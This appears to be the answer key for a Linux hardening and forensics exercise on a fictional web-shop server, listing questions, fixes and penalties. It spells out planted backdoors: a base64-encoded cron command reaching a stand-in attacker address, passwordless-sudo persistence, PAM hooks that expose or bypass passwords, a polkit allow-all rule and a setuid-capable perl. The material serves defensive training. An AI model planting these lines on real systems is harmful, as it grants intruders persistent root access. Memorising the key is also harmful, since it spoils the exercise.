# Answer key — Hartwell Leatherworks Web Shop Server

- Scenario: `debian12-tannery-hard` · target: Debian · difficulty: hard
- Seed: `72413` (the same scenario and seed always produce this exact key)
- Maximum score: **197** points

> Keep this file off the image. Anything marked INERT is a harmless stand-in planted for training and is removed by `bluefire revert`.

## Values chosen by the seed

- `atkip` = `198.51.100.147`
- `atkport` = `9001`
- `intruder` = `wren`
- `pastehost` = `paste.quickbin.io`
- `pkgname` = `sshuttle`
- `table` = `card_tokens`

## Forensics questions

### 1. Forensics Question 1 correct — +6 pts

- Check: `fq-paste` (`forensics.evidence`, Forensics)
- Question: Before leaving, the web developer used odile's account. An old Firefox profile that is no longer in use still has its browsing history. To which paste site did they upload something? ( EXAMPLE: example.com )
- Accepted answers: `paste.quickbin.io`
- How to fix: The answer is in a browser history database: open it with `sqlite3 <file> 'select url, title from moz_places'` (Chrome/Edge: table urls), DB Browser for SQLite, or just `strings`.
- Planted by the build: write Forensics Question 1.txt to the desktop; write the evidence (sqlite) to ~odile/.mozilla/firefox-esr/k2v9x1qe.old-esr/places.sqlite

### 2. Forensics Question 2 correct — +6 pts

- Check: `fq-encoded` (`forensics.question`, Forensics)
- Question: One scheduled job hides what it runs in an encoded string. Which IP address does it send to?
- Accepted answers: `198.51.100.147`
- How to fix: Work out the answer from the system and type it after `ANSWER:` in the file on the desktop.
- Planted by the build: write Forensics Question 2.txt to the desktop

### 3. Forensics Question 3 correct — +5 pts

- Check: `fq-dpkg` (`forensics.evidence`, Forensics)
- Question: The package manager's older, compressed log shows a tool that was installed late one night and removed a few minutes later. Which package was it?
- Accepted answers: `sshuttle`
- How to fix: The answer is in a rotated, compressed log: `zcat`/`zgrep` it (Windows: 7-Zip).
- Planted by the build: write Forensics Question 3.txt to the desktop; write the evidence (gzip) to /var/log/dpkg.log.2.gz

### 4. Forensics Question 4 correct — +7 pts

- Check: `fq-sqli` (`forensics.evidence`, Forensics)
- Question: An older, compressed web server log shows the shop's search page being used to read the database. Which table did the attacker read? (the request is percent-encoded)
- Accepted answers: `card_tokens`
- How to fix: The answer is in a rotated, compressed log: `zcat`/`zgrep` it (Windows: 7-Zip).
- Planted by the build: write Forensics Question 4.txt to the desktop; write the evidence (gzip) to /var/log/nginx/access.log.3.gz

### 5. Forensics Question 5 correct — +6 pts

- Check: `fq-refund` (`forensics.evidence`, Forensics)
- Question: The payment log in /var/log/hartwell records times as Unix timestamps. On which date (UTC) was the refund to the unknown card issued? ( EXAMPLE: 2026-01-31 )
- Accepted answers: `2026-02-27`, `27/02/2026`, `02/27/2026`, `27 February 2026`, `February 27 2026`
- How to fix: The answer is in the planted file (shell histories are hidden dot files: `ls -a`, `cat ~user/.bash_history`; PowerShell keeps its history in AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine).
- Planted by the build: write Forensics Question 5.txt to the desktop; write the evidence (file) to /var/log/hartwell/payments.log

### 6. Forensics Question 6 correct — +6 pts

- Check: `fq-tamper` (`forensics.evidence`, Forensics)
- Question: One file in the public catalogue (/srv/ftp/catalogue) no longer matches the checksum list published next to it. Which file? ( EXAMPLE: summer.pdf )
- Accepted answers: `belts-and-bags.pdf`
- How to fix: The answer is in the planted file (shell histories are hidden dot files: `ls -a`, `cat ~user/.bash_history`; PowerShell keeps its history in AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine).
- Planted by the build: write Forensics Question 6.txt to the desktop; write the evidence (file) to /srv/ftp/catalogue/SHA256SUMS

## Scored vulnerabilities

### 1. Removed unauthorized user wren — +4 pts

- Check: `rm-intruder` (`user.unauthorized`, Accounts)
- How to fix: Delete the account (Linux: `sudo deluser --remove-home wren`; Windows: `net user wren /delete`). It is not on the README's list of authorized users.
- Planted by the build: create user wren

### 2. User cosmo is no longer an administrator — +4 pts

- Check: `cosmo-admin` (`admin.unauthorized`, Accounts)
- How to fix: Remove cosmo from the administrators group (Linux: `sudo gpasswd -d cosmo sudo`; Windows: `net localgroup Administrators cosmo /delete`). The README lists them as a standard user.
- Planted by the build: ensure user cosmo exists; add cosmo to the administrators group

### 3. Weak password of delia changed — +3 pts

- Check: `delia-weak` (`user.weak_password`, Accounts)
- How to fix: The account uses the password `leather1`. Set a strong one (`sudo passwd delia`).
- Planted by the build: ensure user delia exists; set the password of delia to leather1

### 4. System account www-data can no longer log in with a shell — +4 pts

- Check: `www-shell` (`user.system_shell`, Accounts)
- How to fix: `sudo usermod -s /usr/sbin/nologin www-data`. Service accounts must not have an interactive shell.
- Planted by the build: set the shell of www-data to /bin/bash

### 5. Group dispatch created with the requested members — +3 pts

- Check: `dispatch` (`task.group`, Accounts)
- How to fix: Create the group and add bertil, fenwick (Linux: `sudo groupadd dispatch`, `sudo gpasswd -a <user> dispatch`; Windows: `net localgroup dispatch /add`).
- Planted by the build: none (verifies that group dispatch does not exist yet)

### 6. Password quality: minclass is at least 3 — part of group `pw` (9 pts, proportional)

- Check: `pw-classes` (`policy.pam_pwquality`, Password policy)
- How to fix: Set `minclass = <value>` (at least 3) in /etc/security/pwquality.conf, or as an option on the pam_pwquality.so line in /etc/pam.d/common-password. libpam-pwquality must be installed.
- Planted by the build: set minclass = 1 in /etc/security/pwquality.conf and remove the option from the PAM line

### 7. login.defs: PASS_MIN_DAYS set to at least 1 — part of group `pw` (9 pts, proportional)

- Check: `pw-mindays` (`policy.login_defs`, Password policy)
- How to fix: In /etc/login.defs set `PASS_MIN_DAYS	<value>` so that the value is at least 1.
- Planted by the build: set PASS_MIN_DAYS to "0" in /etc/login.defs

### 8. Password history enforced (remember at least 5) — part of group `pw` (9 pts, proportional)

- Check: `pw-history` (`policy.pam_remember`, Password policy)
- How to fix: Add `remember=5` to the pam_unix.so line in /etc/pam.d/common-password (or use pam_pwhistory.so with remember=5).
- Planted by the build: remove any remember= option from /etc/pam.d/common-password

### 9. A cron job no longer runs a base64-encoded command — +6 pts

- Check: `cron-encoded` (`backdoor.line`, Packages and malware)
- How to fix: Remove the line `*/20 * * * * root echo L3Vzci9sb2NhbC9saWIvaGFydHdlbGwvaW1nY2FjaGUgLS11cHN0cmVhbSAxOTguNTEuMTAwLjE0Nzo5MDAxIC0tcXVpZXQ= | base64 -d | sh >/dev/null 2>&1` from /etc/cron.d/hw-imagecache (or delete the file if nothing else is in it). Delete /usr/local/lib/hartwell/imgcache as well.
- Planted by the build: add `*/20 * * * * root echo L3Vzci9sb2NhbC9saWIvaGFydHdlbGwvaW1nY2FjaGUgLS11cHN0cmVhbSAxOTguNTEuMTAwLjE0Nzo5MDAxIC0tcXVpZXQ= | base64 -d | sh >/dev/null 2>&1` to /etc/cron.d/hw-imagecache; create the inert placeholder /usr/local/lib/hartwell/imgcache
- **INERT TRAINING ARTIFACT:** The line only names a placeholder script that does nothing (exit 0).

### 10. systemd-tmpfiles no longer re-creates a passwordless sudo rule at every boot — +7 pts

- Check: `tmpfiles` (`backdoor.line`, Packages and malware)
- How to fix: /usr/lib/tmpfiles.d/hartwell-cache.conf makes systemd-tmpfiles write /etc/sudoers.d/zz-cache (gaspard ALL=(ALL) NOPASSWD: ALL) at every boot, so deleting the sudoers file alone does not last. Delete the tmpfiles.d file (and the sudoers file if it exists).
- Planted by the build: add `f+ /etc/sudoers.d/zz-cache 0440 root root - gaspard ALL=(ALL) NOPASSWD: ALL` to /usr/lib/tmpfiles.d/hartwell-cache.conf

### 11. A polkit rule no longer lets fenwick do anything as root without a password — +6 pts

- Check: `polkit-rule` (`backdoor.line`, Packages and malware)
- How to fix: Remove the line `polkit.addRule(function(action, who) { if (who.user == "fenwick") { return polkit.Result.YES; } });` from /etc/polkit-1/rules.d/45-hartwell-ops.rules (or delete the file if nothing else is in it).
- Planted by the build: add `polkit.addRule(function(action, who) { if (who.user == "fenwick") { return polkit.Result.YES; } });` to /etc/polkit-1/rules.d/45-hartwell-ops.rules

### 12. D-Bus can no longer start an unknown program as root on request — part of group `dbus` (8 pts, all_or_nothing)

- Check: `dbus-service` (`backdoor.line`, Packages and malware)
- How to fix: Remove the line `Exec=/usr/local/libexec/hw-stockd` from /usr/share/dbus-1/system-services/org.hartwell.Stock.service (or delete the file if nothing else is in it). Delete /usr/local/libexec/hw-stockd as well.
- Planted by the build: add `Exec=/usr/local/libexec/hw-stockd` to /usr/share/dbus-1/system-services/org.hartwell.Stock.service; create the inert placeholder /usr/local/libexec/hw-stockd
- **INERT TRAINING ARTIFACT:** The line only names a placeholder script that does nothing (exit 0).

### 13. The system bus no longer lets every user call the rogue service — part of group `dbus` (8 pts, all_or_nothing)

- Check: `dbus-policy` (`backdoor.line`, Packages and malware)
- How to fix: Remove the line `<busconfig><policy context="default"><allow own="org.hartwell.Stock"/><allow send_destination="org.hartwell.Stock"/></policy></busconfig>` from /etc/dbus-1/system.d/org.hartwell.Stock.conf (or delete the file if nothing else is in it).
- Planted by the build: add `<busconfig><policy context="default"><allow own="org.hartwell.Stock"/><allow send_destination="org.hartwell.Stock"/></policy></busconfig>` to /etc/dbus-1/system.d/org.hartwell.Stock.conf

### 14. Login shells no longer replace sudo with a password-capturing wrapper — +6 pts

- Check: `profile-alias` (`backdoor.line`, Packages and malware)
- How to fix: Remove the line `alias sudo='/usr/local/lib/hartwell/.sudo-cache'` from /etc/profile.d/zz-hartwell-aliases.sh (or delete the file if nothing else is in it). Delete /usr/local/lib/hartwell/.sudo-cache as well.
- Planted by the build: add `alias sudo='/usr/local/lib/hartwell/.sudo-cache'` to /etc/profile.d/zz-hartwell-aliases.sh; create the inert placeholder /usr/local/lib/hartwell/.sudo-cache
- **INERT TRAINING ARTIFACT:** The line only names a placeholder script that does nothing (exit 0).

### 15. Loading the USB storage driver no longer runs an unknown program as root — +6 pts

- Check: `modprobe-hook` (`backdoor.line`, Packages and malware)
- How to fix: Remove the line `install usb_storage /usr/local/sbin/hw-usbmount; /sbin/modprobe --ignore-install usb_storage $CMDLINE_OPTS` from /etc/modprobe.d/hartwell-usb.conf (or delete the file if nothing else is in it). Delete /usr/local/sbin/hw-usbmount as well.
- Planted by the build: add `install usb_storage /usr/local/sbin/hw-usbmount; /sbin/modprobe --ignore-install usb_storage $CMDLINE_OPTS` to /etc/modprobe.d/hartwell-usb.conf; create the inert placeholder /usr/local/sbin/hw-usbmount
- **INERT TRAINING ARTIFACT:** The line only names a placeholder script that does nothing (exit 0).

### 16. Every new password is no longer handed to an unknown program — +7 pts

- Check: `pam-passwd` (`backdoor.line`, Packages and malware)
- How to fix: Remove the line `password	optional	pam_exec.so quiet expose_authtok /usr/local/sbin/hw-pwsync` from /etc/pam.d/common-password (or delete the file if nothing else is in it). Delete /usr/local/sbin/hw-pwsync as well.
- Planted by the build: add `password	optional	pam_exec.so quiet expose_authtok /usr/local/sbin/hw-pwsync` to /etc/pam.d/common-password; create the inert placeholder /usr/local/sbin/hw-pwsync
- **INERT TRAINING ARTIFACT:** The line only names a placeholder script that does nothing (exit 0).

### 17. SSH no longer accepts any password for members of the netdev group — +8 pts

- Check: `pam-sshd` (`backdoor.line`, Packages and malware)
- How to fix: Remove the line `auth       sufficient   pam_succeed_if.so quiet user ingroup netdev` from /etc/pam.d/sshd (or delete the file if nothing else is in it).
- Planted by the build: add `auth       sufficient   pam_succeed_if.so quiet user ingroup netdev` to /etc/pam.d/sshd

### 18. User lookups no longer consult an unknown NSS module (hwcache) in /etc/nsswitch.conf: passwd: set to a value not matching hwcache — +5 pts

- Check: `nss` (`config.setting`, Service hardening)
- How to fix: In /etc/nsswitch.conf set `passwd: <value>` so that the value is a value not matching hwcache.
- Planted by the build: set passwd: to "files hwcache systemd" in /etc/nsswitch.conf

### 19. sshd no longer asks an unknown program for extra login keys — +7 pts

- Check: `ssh-keycmd` (`backdoor.line`, Packages and malware)
- How to fix: Remove the line `AuthorizedKeysCommand /usr/local/lib/hartwell/keyfetch %u` from /etc/ssh/sshd_config.d/15-shop-sync.conf (or delete the file if nothing else is in it). Delete /usr/local/lib/hartwell/keyfetch as well.
- Planted by the build: add `AuthorizedKeysCommand /usr/local/lib/hartwell/keyfetch %u` to /etc/ssh/sshd_config.d/15-shop-sync.conf; create the inert placeholder /usr/local/lib/hartwell/keyfetch
- **INERT TRAINING ARTIFACT:** The line only names a placeholder script that does nothing (exit 0).

### 20. perl no longer carries the cap_setuid capability (any user could become root) — +7 pts

- Check: `cap-perl` (`file.capability`, Files and permissions)
- How to fix: `sudo setcap -r /usr/bin/perl` removes the capability (find others with `getcap -r / 2>/dev/null`).
- Planted by the build: setcap cap_setuid+ep /usr/bin/perl

### 21. A copy of tar that can read any file (cap_dac_read_search) is gone — +6 pts

- Check: `cap-tar` (`file.capability`, Files and permissions)
- How to fix: /usr/local/lib/hartwell/stock-archiver is a copy of /usr/bin/tar carrying the capability cap_dac_read_search+ep: delete it (or `sudo setcap -r` it). Find such files with `getcap -r / 2>/dev/null`.
- Planted by the build: copy /usr/bin/tar to /usr/local/lib/hartwell/stock-archiver; setcap cap_dac_read_search+ep /usr/local/lib/hartwell/stock-archiver

### 22. Removed SUID bit from /usr/bin/flock — +5 pts

- Check: `suid-flock` (`suid.unauthorized`, Files and permissions)
- How to fix: `sudo chmod u-s,g-s /usr/bin/flock`. This program is not meant to run with elevated rights; with the bit set any user can use it to act as root.
- Planted by the build: set the SUID bit on /usr/bin/flock

### 23. nginx: server_tokens set to off — +3 pts

- Check: `nginx-tokens` (`nginx.setting`, Service hardening)
- How to fix: In /etc/nginx/nginx.conf set `server_tokens <value>` so that the value is off. Then `sudo systemctl reload nginx`.
- Planted by the build: install package nginx if missing; set server_tokens to "on" in /etc/nginx/nginx.conf

### 24. Removed exposed database backup from the web root — +5 pts

- Check: `web-backup` (`web.exposed`, Service hardening)
- How to fix: Delete /var/www/html/site-backup.sql.bak (or move it out of the web root). Anyone who can reach the site can download it.
- Planted by the build: create /var/www/html/site-backup.sql.bak

### 25. Database root can no longer log in from any host — +6 pts

- Check: `db-root` (`mysql.account`, Service hardening)
- How to fix: `DROP USER 'root'@'%';` (root should only exist for localhost).
- Planted by the build: install the database server if missing; run: CREATE USER 'root'@'%' IDENTIFIED BY '<random>'

### 26. vsftpd: anon_upload_enable set to NO — +5 pts

- Check: `ftp-upload` (`vsftpd.setting`, Service hardening)
- How to fix: In /etc/vsftpd.conf set `anon_upload_enable=<value>` so that the value is NO. Then `sudo systemctl restart vsftpd`.
- Planted by the build: install package vsftpd if missing; set anon_upload_enable to "YES" in /etc/vsftpd.conf

### 27. vsftpd: anon_mkdir_write_enable set to NO — +4 pts

- Check: `ftp-mkdir` (`vsftpd.setting`, Service hardening)
- How to fix: In /etc/vsftpd.conf set `anon_mkdir_write_enable=<value>` so that the value is NO. Then `sudo systemctl restart vsftpd`.
- Planted by the build: install package vsftpd if missing; set anon_mkdir_write_enable to "YES" in /etc/vsftpd.conf

### 28. Kernel parameter kernel.unprivileged_bpf_disabled set to at least 1 — +4 pts

- Check: `k-bpf` (`sysctl.setting`, Kernel and network)
- How to fix: Set `kernel.unprivileged_bpf_disabled = <value>` (at least 1) in /etc/sysctl.conf or a file in /etc/sysctl.d/, then run `sudo sysctl --system`.
- Planted by the build: set kernel.unprivileged_bpf_disabled = 0 in /etc/sysctl.conf and in the running kernel

### 29. Kernel parameter fs.suid_dumpable set to 0 — +4 pts

- Check: `k-dump` (`sysctl.setting`, Kernel and network)
- How to fix: Set `fs.suid_dumpable = <value>` (0) in /etc/sysctl.conf or a file in /etc/sysctl.d/, then run `sudo sysctl --system`.
- Planted by the build: set fs.suid_dumpable = 2 in /etc/sysctl.conf and in the running kernel

### 30. Firewall (UFW) enabled — part of group `fw` (6 pts, all_or_nothing)

- Check: `fw-on` (`firewall.ufw_enabled`, Kernel and network)
- How to fix: Run `sudo ufw enable`.
- Planted by the build: install ufw if missing; disable ufw

### 31. UFW: DEFAULT_INPUT_POLICY set to DROP or REJECT — part of group `fw` (6 pts, all_or_nothing)

- Check: `fw-default` (`firewall.ufw_default`, Kernel and network)
- How to fix: In /etc/default/ufw set `DEFAULT_INPUT_POLICY=<value>` so that the value is DROP or REJECT. The supported way is `sudo ufw default deny incoming`.
- Planted by the build: install package ufw if missing; set DEFAULT_INPUT_POLICY to "\"ACCEPT\"" in /etc/default/ufw

### 32. Removed unnecessary firewall rule allowing 6667/tcp — +4 pts

- Check: `fw-irc` (`firewall.ufw_extra_rule`, Kernel and network)
- How to fix: `sudo ufw status numbered`, then `sudo ufw delete allow 6667/tcp`. Only ports of required services should be open.
- Planted by the build: add ufw rule: allow 6667/tcp

### 33. Prohibited software hydra removed — +3 pts

- Check: `rm-hydra` (`package.prohibited`, Packages and malware)
- How to fix: Remove the package: `sudo apt purge hydra`. It is not on the README's list of authorized software.
- Planted by the build: install package hydra

### 34. Prohibited software dsniff removed — +3 pts

- Check: `rm-dsniff` (`package.prohibited`, Packages and malware)
- How to fix: Remove the package: `sudo apt purge dsniff`. It is not on the README's list of authorized software.
- Planted by the build: install package dsniff

### 35. Removed file containing personal information ~delia/Downloads/card-export.csv — +3 pts

- Check: `rm-cards` (`file.prohibited`, Files and permissions)
- How to fix: Delete ~delia/Downloads/card-export.csv. Non-work media and files that expose passwords or personal data are not allowed on company machines.
- Planted by the build: create file containing personal information at ~delia/Downloads/card-export.csv

## Penalties (things that must not be broken)

### 1. Business file /srv/ftp/catalogue/spring-2026.pdf was deleted — -6 pts

- Check: `keep-spring` (`file.required`, Files and permissions)
- How to fix: Files in the business locations named by the README must be kept, even if they are media files. Restore /srv/ftp/catalogue/spring-2026.pdf.
- Planted by the build: create /srv/ftp/catalogue/spring-2026.pdf if it does not exist

### 2. Business file /srv/ftp/catalogue/belts-and-bags.pdf was deleted — -6 pts

- Check: `keep-belts` (`file.required`, Files and permissions)
- How to fix: Files in the business locations named by the README must be kept, even if they are media files. Restore /srv/ftp/catalogue/belts-and-bags.pdf.
- Planted by the build: create /srv/ftp/catalogue/belts-and-bags.pdf if it does not exist

### 3. Business file /srv/ftp/catalogue/care-guide.pdf was deleted — -6 pts

- Check: `keep-care` (`file.required`, Files and permissions)
- How to fix: Files in the business locations named by the README must be kept, even if they are media files. Restore /srv/ftp/catalogue/care-guide.pdf.
- Planted by the build: create /srv/ftp/catalogue/care-guide.pdf if it does not exist

### 4. /etc/ssh/sshd_config: Port no longer 2222 — -8 pts

- Check: `ssh-port-keep` (`config.keep`, Service hardening)
- How to fix: The README requires Port to stay 2222 in /etc/ssh/sshd_config. Put it back.
- Planted by the build: ensure Port is "2222" in /etc/ssh/sshd_config

### 5. vsftpd: anonymous_enable no longer YES — -8 pts

- Check: `ftp-anon-keep` (`vsftpd.keep`, Service hardening)
- How to fix: The README requires anonymous_enable to stay YES in /etc/vsftpd.conf. Put it back.
- Planted by the build: install package vsftpd if missing; ensure anonymous_enable is "YES" in /etc/vsftpd.conf

### 6. Firewall no longer allows 2222/tcp, which a critical service needs — -6 pts

- Check: `fw-ssh` (`firewall.ufw_required_rule`, Kernel and network)
- How to fix: `sudo ufw allow 2222/tcp`. Required services must stay reachable.
- Planted by the build: ensure ufw allows 2222/tcp

### 7. Firewall no longer allows 21/tcp, which a critical service needs — -6 pts

- Check: `fw-ftp` (`firewall.ufw_required_rule`, Kernel and network)
- How to fix: `sudo ufw allow 21/tcp`. Required services must stay reachable.
- Planted by the build: ensure ufw allows 21/tcp

### 8. Firewall no longer allows 80/tcp, which a critical service needs — -6 pts

- Check: `fw-http` (`firewall.ufw_required_rule`, Kernel and network)
- How to fix: `sudo ufw allow 80/tcp`. Required services must stay reachable.
- Planted by the build: ensure ufw allows 80/tcp

### 9. Your own account (maren) was locked, demoted or removed — -6 pts

- Check: `auto-user-you-maren` (`user.you`, Accounts)
- How to fix: Do not lock, disable, delete or demote the account you are logged in as.
- Planted by the build: ensure account maren exists and is an administrator (an existing password is left alone)
- Generated automatically from the README facts.

### 10. Authorized administrator ivo lost administrator rights — -6 pts

- Check: `auto-admin-authorized-ivo` (`admin.authorized`, Accounts)
- How to fix: Keep ivo in the administrators group; the README lists them as an administrator.
- Planted by the build: ensure user ivo exists; ensure ivo is an administrator
- Generated automatically from the README facts.

### 11. Authorized administrator sunniva lost administrator rights — -6 pts

- Check: `auto-admin-authorized-sunniva` (`admin.authorized`, Accounts)
- How to fix: Keep sunniva in the administrators group; the README lists them as an administrator.
- Planted by the build: ensure user sunniva exists; ensure sunniva is an administrator
- Generated automatically from the README facts.

### 12. Authorized user odile was removed — -6 pts

- Check: `auto-user-authorized-odile` (`user.authorized`, Accounts)
- How to fix: Do not delete accounts that the README lists as authorized. Recreate odile to clear the penalty.
- Planted by the build: ensure user odile exists
- Generated automatically from the README facts.

### 13. Authorized user bertil was removed — -6 pts

- Check: `auto-user-authorized-bertil` (`user.authorized`, Accounts)
- How to fix: Do not delete accounts that the README lists as authorized. Recreate bertil to clear the penalty.
- Planted by the build: ensure user bertil exists
- Generated automatically from the README facts.

### 14. Authorized user cosmo was removed — -6 pts

- Check: `auto-user-authorized-cosmo` (`user.authorized`, Accounts)
- How to fix: Do not delete accounts that the README lists as authorized. Recreate cosmo to clear the penalty.
- Planted by the build: ensure user cosmo exists
- Generated automatically from the README facts.

### 15. Authorized user delia was removed — -6 pts

- Check: `auto-user-authorized-delia` (`user.authorized`, Accounts)
- How to fix: Do not delete accounts that the README lists as authorized. Recreate delia to clear the penalty.
- Planted by the build: ensure user delia exists
- Generated automatically from the README facts.

### 16. Authorized user fenwick was removed — -6 pts

- Check: `auto-user-authorized-fenwick` (`user.authorized`, Accounts)
- How to fix: Do not delete accounts that the README lists as authorized. Recreate fenwick to clear the penalty.
- Planted by the build: ensure user fenwick exists
- Generated automatically from the README facts.

### 17. Authorized user gaspard was removed — -6 pts

- Check: `auto-user-authorized-gaspard` (`user.authorized`, Accounts)
- How to fix: Do not delete accounts that the README lists as authorized. Recreate gaspard to clear the penalty.
- Planted by the build: ensure user gaspard exists
- Generated automatically from the README facts.

### 18. Authorized user sysbackup was removed — -6 pts

- Check: `auto-user-authorized-sysbackup` (`user.authorized`, Accounts)
- How to fix: Do not delete accounts that the README lists as authorized. Recreate sysbackup to clear the penalty.
- Planted by the build: ensure user sysbackup exists
- Generated automatically from the README facts.

### 19. Critical service nginx is stopped, disabled or removed — -6 pts

- Check: `auto-service-required-nginx` (`service.required`, Services)
- How to fix: The README names nginx as a critical service: keep it installed, enabled and running.
- Planted by the build: install package nginx if missing; ensure service nginx is enabled and running
- Generated automatically from the README facts.

### 20. Critical service mysql is stopped, disabled or removed — -6 pts

- Check: `auto-service-required-mysql` (`service.required`, Services)
- How to fix: The README names mysql as a critical service: keep it installed, enabled and running.
- Planted by the build: install package default-mysql-server if missing; ensure service mysql is enabled and running
- Generated automatically from the README facts.

### 21. Critical service vsftpd is stopped, disabled or removed — -6 pts

- Check: `auto-service-required-vsftpd` (`service.required`, Services)
- How to fix: The README names vsftpd as a critical service: keep it installed, enabled and running.
- Planted by the build: install package vsftpd if missing; ensure service vsftpd is enabled and running
- Generated automatically from the README facts.

### 22. Critical service ssh is stopped, disabled or removed — -6 pts

- Check: `auto-service-required-ssh` (`service.required`, Services)
- How to fix: The README names ssh as a critical service: keep it installed, enabled and running.
- Planted by the build: install package openssh-server if missing; ensure service ssh is enabled and running
- Generated automatically from the README facts.

### 23. Required software nmap was removed — -6 pts

- Check: `auto-package-required-nmap` (`package.required`, Packages and malware)
- How to fix: The README lists nmap as required or authorized. Reinstall it.
- Planted by the build: install package nmap if missing
- Generated automatically from the README facts.

## Engine

- Stopping the scoring engine costs 8 pts each time it is detected.
